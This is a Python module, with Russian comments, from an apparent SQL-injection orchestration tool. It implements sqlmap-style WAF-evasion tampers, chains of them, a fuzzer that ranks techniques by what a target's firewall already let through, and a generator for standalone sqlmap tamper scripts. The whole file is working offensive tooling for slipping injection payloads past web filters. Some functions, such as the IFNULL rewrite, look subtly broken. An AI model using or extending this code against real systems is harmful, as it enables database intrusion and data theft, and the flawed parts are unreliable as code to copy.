"""
sqlo/tamper/extra.py — расширенные тамперы и фаззер (п.12 ТЗ).

Новое:
  EXTRA_TAMPERS            — 10+ техник обхода WAF (space2hash,
                             versionedkeywords, nonrecursivereplacement,
                             ifnull2ifx, equaltolike, apostophemask,
                             charunicodeencode, space2multiples,
                             orderbynull, greatestbypass)
  TamperChain              — композитные цепочки (применение N тамперов)
  mutate()                 — улучшенный мутатор оригинала: детерминированный
                             режим (seed), приоритет по профилю WAF,
                             авто-комбинации до 3 тамперов
  generate_tamper_from_sample() — эмуляция sqlmap --generate-tamper:
             по «отклонённому» и «прошедшему» образцу подбирается тампер,
             превращающий первый во второй (по полезной нагрузке).
"""
from __future__ import annotations

import random
import re
from typing import Callable, Dict, List, Optional

from sqlo.tamper.builtin import BUILTIN_TAMPERS


# ---------------------------------------------------------------------------
# Дополнительные техники (названия совместимы с sqlmap tamper-ами)
# ---------------------------------------------------------------------------
def t_space2hash(p: str) -> str:
    return p.replace(" ", "#\n")


def t_space2morecomment(p: str) -> str:
    return re.sub(r"\s+", "/***/", p)


def t_space2multiples(p: str) -> str:
    return re.sub(r" ", lambda m: random.choice(
        ["%09", "%0a", "%0d", "/**/", "  "]), p)


def t_versionedkeywords(p: str) -> str:
    out = p
    for kw in ("SELECT", "UNION", "AND", "OR"):
        out = out.replace(kw, f"/*!{kw}*/").replace(kw.lower(),
                                                    f"/*!{kw}*/")
    return out


def t_nonrecursivereplacement(p: str) -> str:
    """Обход чёрных списков слов: SEL/**/ECT -> SELECT после канонизации WAF."""
    out = p
    for kw in ("select", "union", "or", "and", "sleep"):
        pat = re.compile(re.escape(kw), re.I)
        out = pat.sub(lambda m: m.group(0)[:len(m.group(0)) // 2]
                      + "/**/" + m.group(0)[len(m.group(0)) // 2:], out)
    return out


def t_ifnull2ifx(p: str) -> str:
    return (p.replace("IFNULL(", "(CASE WHEN (")
            .replace(",", ") THEN ")
            .replace(")", ",1) END)", 1))


def t_equaltolike(p: str) -> str:
    return p.replace("=", " LIKE ")


def t_greatestbypass(p: str) -> str:
    """'a'='b' -> GREATEST(a,b)=a (обход операторных сигнатур)."""
    return re.sub(r"'(\w+)'='(\w+)'", r"GREATEST(\1,\2)=\1", p)


def t_apostophemask(p: str) -> str:
    return p.replace("'", "\\'")


def t_charunicodeencode(p: str) -> str:
    return "".join(c if c.isalnum() else f"%u{ord(c):04x}" for c in p)


def t_orderbynull(p: str) -> str:
    return re.sub(r"ORDER BY (\d+)", r"ORDER BY NULL-- \1", p)


EXTRA_TAMPERS: Dict[str, Callable[[str], str]] = {
    "space2hash": t_space2hash,
    "space2morecomment": t_space2morecomment,
    "space2multiples": t_space2multiples,
    "versionedkeywords": t_versionedkeywords,
    "nonrecursivereplacement": t_nonrecursivereplacement,
    "ifnull2ifx": t_ifnull2ifx,
    "equaltolike": t_equaltolike,
    "greatestbypass": t_greatestbypass,
    "apostophemask": t_apostophemask,
    "charunicodeencode": t_charunicodeencode,
    "orderbynull": t_orderbynull,
}


# ---------------------------------------------------------------------------
class TamperChain:
    """Композиция тамперов: chain.apply(payload) = t3(t2(t1(payload)))."""

    def __init__(self, names: List[str],
                 registry: Optional[Dict[str, Callable]] = None):
        self.registry = registry or {**BUILTIN_TAMPERS, **EXTRA_TAMPERS}
        self.fns = [self.registry[n] for n in names if n in self.registry]
        self.names = [n for n in names if n in self.registry]

    def apply(self, payload: str) -> str:
        for fn in self.fns:
            try:
                payload = fn(payload)
            except Exception:
                continue
        return payload

    def __call__(self, payload: str) -> str:
        return self.apply(payload)

    def __repr__(self) -> str:
        return f"TamperChain({'->'.join(self.names)})"


# ---------------------------------------------------------------------------
def mutate(payload: str, count: int = 8,
           extra_tampers: Optional[Dict] = None,
           seed: Optional[int] = None,
           waf_profile: Optional[List[str]] = None,
           max_depth: int = 3) -> List[str]:
    """Улучшенный мутатор (замена/надстройка над оригинальным mutate).

    Отличия от оригинала:
      * seed — воспроизводимость прогонов (важно для регрессий);
      * waf_profile — список имён тамперов, которые ДАННЫЙ WAF уже пропустил;
        они получают приоритет (первыми одиночные, затем их пары);
      * max_depth — глубина комбинаций (2..3 вместо фиксированных 2);
      * C++ ядро sqli_core используется, если собрано (как в оригинале).
    """
    try:  # C++ ядро (оригинальное поведение сохраняем)
        import sqli_core
        if getattr(sqli_core, "__file__", "").endswith(".so"):
            out = sqli_core.mutate(payload, count, extra_tampers or {})
            if isinstance(out, list):
                return out
    except Exception:
        pass

    rng = random.Random(seed)
    tampers: Dict[str, Callable] = dict(BUILTIN_TAMPERS)
    tampers.update(EXTRA_TAMPERS)
    if extra_tampers:
        tampers.update(extra_tampers)

    priority = [tampers[n] for n in (waf_profile or []) if n in tampers]
    rest = [fn for name, fn in tampers.items()
            if not priority or fn is not priority[0] and name not in
            (waf_profile or [])]

    results: List[str] = [payload]
    seen = {payload}

    def add(v: str):
        if v not in seen:
            seen.add(v)
            results.append(v)

    # 1) одиночные применения (приоритет WAF-профиля первыми)
    for fn in priority + rest:
        try:
            add(fn(payload))
        except Exception:
            continue
    # 2) случайные комбинации глубиной до max_depth
    pool = (priority * 2 + rest) or [lambda p: p]
    while len(results) < count:
        depth = rng.randint(2, max_depth)
        cur = payload
        try:
            for _ in range(depth):
                cur = rng.choice(pool)(cur)
            add(cur)
        except Exception:
            continue
        if len(seen) > count * 6:  # защита от бесконечного цикла
            break
    return results[:count]


# ---------------------------------------------------------------------------
def generate_tamper_from_sample(rejected: str, accepted: str) -> str:
    """Эмуляция sqlmap --generate-tamper (п.12): подобрать имя тампера,
    который преобразует 'rejected' форму к проходимой структуре.

    Возвращает строку с рекомендацией (csv имён тамперов) для sqlmap
    --tamper или для внутреннего mutate(). Улучшение п.12: вместо чистых
    эвристик выполняется прямой перебор реестра — если какой-то тампер
    (или пара) точно отображает rejected в accepted, возвращается он;
    иначе включается fallback-эвристика по структурным различиям.
    """
    registry: Dict[str, Callable] = {**BUILTIN_TAMPERS, **EXTRA_TAMPERS}

    # --- точное совпадение одиночным тампером ---------------------------
    for name, fn in registry.items():
        try:
            if fn(rejected) == accepted:
                return name
        except Exception:
            continue

    # --- совпадение парной цепочкой ------------------------------------
    for n1, f1 in registry.items():
        try:
            mid = f1(rejected)
        except Exception:
            continue
        for n2, f2 in registry.items():
            try:
                if f2(mid) == accepted:
                    return f"{n1},{n2}"
            except Exception:
                continue

    # --- частичное улучшение: тампер, сокращающий «дистанцию» -----------
    def dist(x: str) -> int:
        return sum(1 for a, b in zip(x, accepted) if a != b) + abs(
            len(x) - len(accepted))

    best_name, best_d = "", dist(rejected)
    for name, fn in registry.items():
        try:
            d = dist(fn(rejected))
        except Exception:
            continue
        if d < best_d:
            best_name, best_d = name, d

    # --- fallback-эвристика (оригинальная, сохранена) --------------------
    hints: List[str] = []
    if " " in rejected and "/" in accepted:
        hints.append("space2comment")
    if rejected.lower() != rejected or any(
            a.lower() == b for a, b in zip(rejected, accepted)
            if a != b):
        hints.append("randomcase")
    if "%" in accepted:
        hints.append("charencode")
    if re.search(r"/\*!\d*SELECT", accepted, re.I):
        hints.append("versionedkeywords")
    if "!=" in accepted or "LIKE" in accepted.upper():
        hints.append("equaltolike")
    if re.search(r"SEL.*?ECT", accepted, re.I) and "/**/" in accepted:
        hints.append("nonrecursivereplacement")
    if best_name:
        hints.insert(0, best_name)
    if not hints:  # безопасный дефолт — каскад базовых
        hints = ["space2comment", "randomcase"]
    return ",".join(dict.fromkeys(hints))


# ---------------------------------------------------------------------------
# П.12: TamperScript — генерация standalone .py файла в формате sqlmap
# (--tamper загрузчик ожидает DEFENCE / tamper() в модуле).
# ---------------------------------------------------------------------------
_TAMPER_TEMPLATE = '''"""{name}.py — автогенератор SQLOrchestra (sqlo/tamper).

Совместим с sqlmap: --tamper={name}
Цепочка: {chain}
Генерация: sqlo.tamper.emit_tamper_script(chain, path)
"""
from __future__ import annotations

import random
import re
from urllib.parse import quote

DEFENCE = "%27protected%27"   # маркер sqlmap (не используется напрямую)


{TAMPERS}


def tamper(payload, **kwargs):
    """Применяет цепочку тамперов к payload."""
    out = payload
    for fn in _CHAIN:
        try:
            out = fn(out)
        except Exception:
            pass
    return out
'''


def emit_tamper_script(chain: List[str], path: str,
                      registry: Optional[Dict[str, Callable]] = None
                      ) -> str:
    """Собрать sqlmap-совместимый tamper-скрипт из цепочки имён.

    Возвращает путь к записанному файлу. Тела функций копируются через
    inspect.getsource — скрипт самодостаточен (без зависимостей от sqlo).
    """
    import inspect
    import os

    reg = registry or {**BUILTIN_TAMPERS, **EXTRA_TAMPERS}
    names = [n for n in chain if n in reg]
    fns = [reg[n] for n in names]
    if not fns:
        raise ValueError(f"empty tamper chain: {chain!r}")

    bodies = []
    for fn in fns:
        src = inspect.getsource(fn)
        bodies.append(src.rstrip() + "\n")
    names_csv = ", ".join(repr(f.__name__) for f in fns)
    bodies.append(f"_CHAIN = [{names_csv}]\n")

    name = "sqlo_" + "_".join(names)[:48]
    code = _TAMPER_TEMPLATE.format(
        name=name,
        chain=" -> ".join(names),
        TAMPERS="\n\n".join(bodies))
    os.makedirs(os.path.dirname(os.path.abspath(path)), exist_ok=True)
    with open(path, "w", encoding="utf-8") as fp:
        fp.write(code)
    return path

